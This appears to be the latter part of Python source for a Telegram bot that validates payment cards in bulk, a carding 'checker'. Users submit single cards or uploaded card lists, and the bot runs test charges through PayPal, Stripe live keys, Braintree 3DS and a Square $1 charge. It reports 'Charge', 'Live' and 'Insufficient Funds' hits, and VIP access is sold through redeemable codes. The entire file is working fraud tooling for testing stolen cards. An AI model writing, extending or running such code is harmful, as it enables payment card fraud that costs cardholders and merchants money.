        gurl = GATEWAYS[gateway_index % len(GATEWAYS)]
        gateway_index += 1
    msg = await bot.reply_to(message, premium_emoji("💳 Checking..."))
    t0 = time.time()
    status, response = await check_card_api(card, gurl)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_response(card, status, response, taken, gurl, gnum, un, us, "Single")
    try: await bot.edit_message_text(text, message.chat.id, msg.message_id)
    except Exception: pass
    if status in ("approved", "live"):
        hit_counter += 1
        st = "🔥 Charge" if status == "approved" and "CHARGE" in str(response).upper() else ("🔥 Approved" if status == "approved" else "💵 Insufficient Funds")
        await send_hit(message.chat.id, hit_counter, un, st, response, gname)

@bot.message_handler(commands=['st'])
async def st_check(message):
    if banned_guard(message): return
    global hit_counter
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    if not STRIPE_KEYS:
        await bot.reply_to(message, premium_emoji("❌ No Stripe keys.")); return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/st [card]</code>")); return
    card = args[0]
    msg = await bot.reply_to(message, premium_emoji("💳 Checking..."))
    t0 = time.time()
    loop = asyncio.get_event_loop()
    result = await loop.run_in_executor(None, check_stripe_sync, card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_stripe_response(card, result, taken, un, us, "Single")
    try: await bot.edit_message_text(text, message.chat.id, msg.message_id)
    except Exception: pass
    ru = str(result).upper()
    if "CHARGE" in ru or "SUCCEEDED" in ru:
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "🔥 Charge", result, "Stripe")
    elif "INSUFFICIENT" in ru or "LIVE" in ru:
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "💵 Insufficient Funds", result, "Stripe")

@bot.message_handler(commands=['vbv'])
async def vbv_check(message):
    if banned_guard(message): return
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/vbv [card]</code>")); return
    card = " ".join(args)
    msg = await bot.reply_to(message, premium_emoji("💳 Checking Braintree 3DS..."))
    t0 = time.time()
    loop = asyncio.get_event_loop()
    rd = await loop.run_in_executor(None, bt_checker.check_card, card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_braintree_response(card, rd, taken, un, us, "Single")
    try: await bot.edit_message_text(text, message.chat.id, msg.message_id)
    except Exception: pass

@bot.message_handler(commands=['sq'])
async def sq_check(message):
    if banned_guard(message): return
    global hit_counter
    uid = message.from_user.id
    ALL_USERS.add(uid)
    if uid not in ADMINS and (uid not in VIP_USERS or VIP_USERS[uid] < time.time()):
        now = time.time()
        if now - last_check_time.get(uid, 0) < ANTI_SPAM_SECONDS:
            await bot.reply_to(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    if not HAS_PLAYWRIGHT:
        await bot.reply_to(message, premium_emoji("❌ Playwright not installed on the server.")); return
    args = message.text.split()[1:]
    if not args:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/sq [card]</code>")); return
    card = " ".join(args)
    msg = await bot.reply_to(message, premium_emoji("🧪 Checking Square 1$...\n⏱ up to 3 minutes"))
    t0 = time.time()
    result = await check_square_card(card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_square_response(card, result, taken, un, us, "Single")
    try: await bot.edit_message_text(text, message.chat.id, msg.message_id)
    except Exception: pass
    if result.get("status") == "CHARGE":
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "🔥 Charge $1", result.get("message", ""), "Square 1$")
    elif result.get("status") == "LIVE":
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "💵 Live (Insufficient)", result.get("message", ""), "Square 1$")

@bot.message_handler(commands=['stop'])
async def stop(message):
    if banned_guard(message): return
    stop_users[message.from_user.id] = True
    await bot.reply_to(message, premium_emoji("🛑 Stopping..."))

# ==================== File Upload ====================
def can_user_check(uid, mode="file"):
    if uid in ADMINS: return True
    if is_banned(uid): return False
    if uid in VIP_USERS and VIP_USERS[uid] > time.time(): return True
    return mode == "single"

@bot.message_handler(content_types=['document'])
async def handle_file_panel(message):
    if banned_guard(message): return
    uid = message.from_user.id
    chat_id = message.chat.id
    ALL_USERS.add(uid)
    if not can_user_check(uid, "file"):
        await bot.reply_to(message, premium_emoji("Please subscribe or contact the admin.")); return
    try:
        fp = await _download_doc(message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        count = 0
        for line in lines: count += len(extract_cards_from_text(line))
        if uid not in ADMINS and uid in VIP_USERS and VIP_USERS[uid] > time.time():
            if count > VIP_FILE_LIMIT:
                await bot.reply_to(message, premium_emoji(f"❌ Max {VIP_FILE_LIMIT} cards for VIP!\n📊 Your file: {count}"))
                try: os.remove(fp)
                except Exception: pass
                return
        pending_files[uid] = {"file_path": fp, "chat_id": chat_id, "ts": time.time()}
        rows = [
            [{"text": "PayPal Check", "callback_data": "gateway_paypal", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["PAYPAL"]}],
            [{"text": "Stripe Check", "callback_data": "gateway_stripe", "style": "primary", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["STRIPE"]}],
            [{"text": "Braintree 3DS", "callback_data": "gateway_braintree", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
            [{"text": "Square 1$", "callback_data": "gateway_square", "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        ]
        await bot.reply_to(message, premium_emoji(f"📁 File Received!\n💳 Cards: {count}\n\nChoose gateway:"), reply_markup=kb(rows))
    except Exception as e:
        await bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

@bot.callback_query_handler(func=lambda call: call.data.startswith("gateway_"))
async def gateway_callback(call):
    try: await bot.answer_callback_query(call.id)
    except Exception: pass
    uid = call.from_user.id
    gtype = call.data.split("_")[1]
    if uid not in pending_files:
        try: await bot.edit_message_text(premium_emoji("❌ File expired."), call.message.chat.id, call.message.message_id)
        except Exception: pass
        return
    if not can_user_check(uid, "file"):
        try: await bot.edit_message_text(premium_emoji("Please subscribe or contact the admin."), call.message.chat.id, call.message.message_id)
        except Exception: pass
        return
    un = call.from_user.username or call.from_user.first_name or "Unknown"
    fp = pending_files[uid]["file_path"]
    chat_id = pending_files[uid]["chat_id"]
    try: await bot.edit_message_text(premium_emoji(f"✅ {gtype.upper()} selected! Processing..."), call.message.chat.id, call.message.message_id)
    except Exception: pass
    gm = {"paypal": "PayPal", "stripe": "Stripe", "braintree": "Braintree 3DS", "square": "Square 1$"}
    gname = gm.get(gtype, "Unknown")
    try:
        if gtype == "paypal": await process_paypal_file(fp, chat_id, gname, un)
        elif gtype == "stripe": await process_stripe_file(fp, chat_id, gname, un)
        elif gtype == "braintree": await process_braintree_file(fp, chat_id, gname, un)
        elif gtype == "square": await process_square_file(fp, chat_id, gname, un)
    except Exception as e:
        try: await bot.send_message(chat_id, premium_emoji(f"❌ Processing error: {e}"))
        except Exception: pass
    pending_files.pop(uid, None)

# ==================== Admin ====================
def _is_admin(msg): return msg.from_user.id in ADMINS

@bot.message_handler(commands=['set_session'])
async def set_session_cmd(message):
    if not _is_admin(message): return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/set_session [string]</code>")); return
    s = parts[1].strip()
    try: StringSession(s)
    except Exception as e:
        await bot.reply_to(message, premium_emoji(f"❌ Invalid session: {e}")); return
    msg = await bot.reply_to(message, premium_emoji("🔄 Saving and reconnecting..."))
    try:
        ok = await reload_telethon(s)
        if ok: await bot.edit_message_text(premium_emoji("✅ Session saved. Telethon is now live."), message.chat.id, msg.message_id)
        else: await bot.edit_message_text(premium_emoji("⚠️ Session saved but Telethon failed to connect."), message.chat.id, msg.message_id)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), message.chat.id, msg.message_id)

@bot.message_handler(commands=['set_square'])
async def set_square_cmd(message):
    if not _is_admin(message): return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await bot.reply_to(message, premium_emoji("💡 Usage: <code>/set_square [url]</code>")); return
    url = parts[1].strip()
    if not url.startswith("http"):
        await bot.reply_to(message, premium_emoji("❌ Must be a URL.")); return
    _save_square_url(url)
    await bot.reply_to(message, premium_emoji(f"✅ Square URL saved:\n<code>{url}</code>"))

@bot.message_handler(commands=['show_square'])
async def show_square_cmd(message):
    if not _is_admin(message): return
    url = _load_square_url()
    await bot.reply_to(message, premium_emoji(f"🧪 Current Square URL:\n<code>{url}</code>"))

@bot.message_handler(commands=['ban_user'])
async def ban_user(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    try:
        target = int(args[0])
        if target == message.from_user.id: return
        add_ban(target)
        await bot.reply_to(message, premium_emoji(f"✅ User <code>{target}</code> banned."))
        try: await bot.send_message(target, premium_emoji("⛔ You can no longer use the bot."))
        except Exception: pass
    except Exception: pass

@bot.message_handler(commands=['unban_user'])
async def unban_user(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    try:
        target = int(args[0])
        if not is_banned(target): return
        remove_ban(target)
        await bot.reply_to(message, premium_emoji(f"✅ User <code>{target}</code> unbanned."))
        try: await bot.send_message(target, premium_emoji("✅ You have been unbanned."))
        except Exception: pass
    except Exception: pass

@bot.message_handler(commands=['show_gateways'])
async def show_gateways_cmd(message):
    if not _is_admin(message): return
    if not GATEWAYS:
        await bot.reply_to(message, premium_emoji("📋 No gateways.")); return
    text = "🌐 <b>Gateways:</b>\n\n"
    for i, url in enumerate(GATEWAYS, 1): text += f"{i}. <code>{url}</code>\n"
    text += f"\n📊 Total: <b>{len(GATEWAYS)}</b>"
    await bot.reply_to(message, premium_emoji(text))

@bot.message_handler(commands=['add'])
async def add_gateway(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    url = args[0].strip()
    if not url.startswith("http"):
        await bot.reply_to(message, premium_emoji("❌ Must be a URL.")); return
    if url not in GATEWAYS:
        GATEWAYS.append(url)
        await bot.reply_to(message, premium_emoji(f"✅ Gateway #{len(GATEWAYS)} added."))

@bot.message_handler(commands=['rmadd'])
async def remove_gateway(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    try:
        if args:
            idx = int(args[0])
            if 1 <= idx <= len(GATEWAYS):
                GATEWAYS.pop(idx - 1)
                await bot.reply_to(message, premium_emoji(f"🗑 Removed #{idx}. Remaining: {len(GATEWAYS)}"))
        else:
            if GATEWAYS:
                GATEWAYS.pop()
                await bot.reply_to(message, premium_emoji("🗑 Last gateway removed."))
    except Exception: pass

@bot.message_handler(commands=['prm'])
async def add_prm(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if len(args) < 2: return
    try:
        VIP_USERS[int(args[0])] = int(time.time()) + (int(args[1]) * 86400)
        await bot.reply_to(message, premium_emoji("✅ VIP added."))
    except Exception: pass

@bot.message_handler(commands=['rmprm'])
async def remove_prm(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args: return
    try:
        VIP_USERS.pop(int(args[0]), None)
        await bot.reply_to(message, premium_emoji("✅ VIP removed."))
    except Exception: pass

@bot.message_handler(commands=['wafa'])
async def wafa_command(message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if len(args) < 2: return
    try:
        duration, max_users = int(args[0]), int(args[1])
        code = "WAFA-" + "-".join("".join(random.choices(string.ascii_uppercase + string.digits, k=4)) for _ in range(3))
        CODES[code] = {"duration": duration, "max_users": max_users, "used": 0, "created": time.time()}
        await bot.reply_to(message, premium_emoji(f"💰 Code: <code>{code}</code>"))
    except Exception: pass

@bot.message_handler(commands=['addkey'])
async def add_stripe_key(message):
    if not _is_admin(message): return
    txt = message.text
    pkm = re.search(r'pk_live_[a-zA-Z0-9]+', txt)
    skm = re.search(r'sk_live_[a-zA-Z0-9]+', txt)
    if not pkm or not skm:
        await bot.reply_to(message, premium_emoji("💡 Usage:\n<code>/addkey pk_live_xxx sk_live_xxx</code>")); return
    pk, sk = pkm.group(0), skm.group(0)
    kid = str(len(STRIPE_KEYS) + 1)
    STRIPE_KEYS[kid] = {"pk": pk, "sk": sk}
    with open('stripe_keys.json', 'w') as f:
        json.dump(STRIPE_KEYS, f)
    await bot.reply_to(message, premium_emoji(f"✅ Stripe Key Saved!\n🆔 ID: <code>{kid}</code>"))

@bot.message_handler(commands=['code'])
async def code_command(message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args: return
    code = args[0].upper()
    if code not in CODES: return
    cd = CODES[code]
    if cd["used"] >= cd["max_users"]: return
    VIP_USERS[message.from_user.id] = int(time.time()) + cd["duration"] * 86400
    cd["used"] += 1
    await bot.reply_to(message, premium_emoji(f"🚀 VIP activated for {cd['duration']} days."))

# ==================== Cleanup ====================
async def cleanup_task():
    while True:
        await asyncio.sleep(300)
        now = time.time()
        for uid, e in list(pending_files.items()):
            if now - e.get("ts", 0) > 1800:
                try: os.remove(e["file_path"])
                except Exception: pass
                pending_files.pop(uid, None)
        for k, e in list(FL_STORAGE.items()):
            try:
                ts = int(k.split("_")[1])
                if now - ts > 3600:
                    try: os.remove(e["fp"])
                    except Exception: pass
                    FL_STORAGE.pop(k, None)
            except Exception: pass

# ==================== Main ====================
async def main():
    global STRIPE_KEYS
    try:
        with open('stripe_keys.json', 'r') as f: STRIPE_KEYS = json.load(f)
    except Exception: STRIPE_KEYS = {}
    await init_telethon()
    asyncio.create_task(cleanup_task())
    print("🚀 Bot Started!")
    await bot.infinity_polling()

if __name__ == "__main__":
    asyncio.run(main())
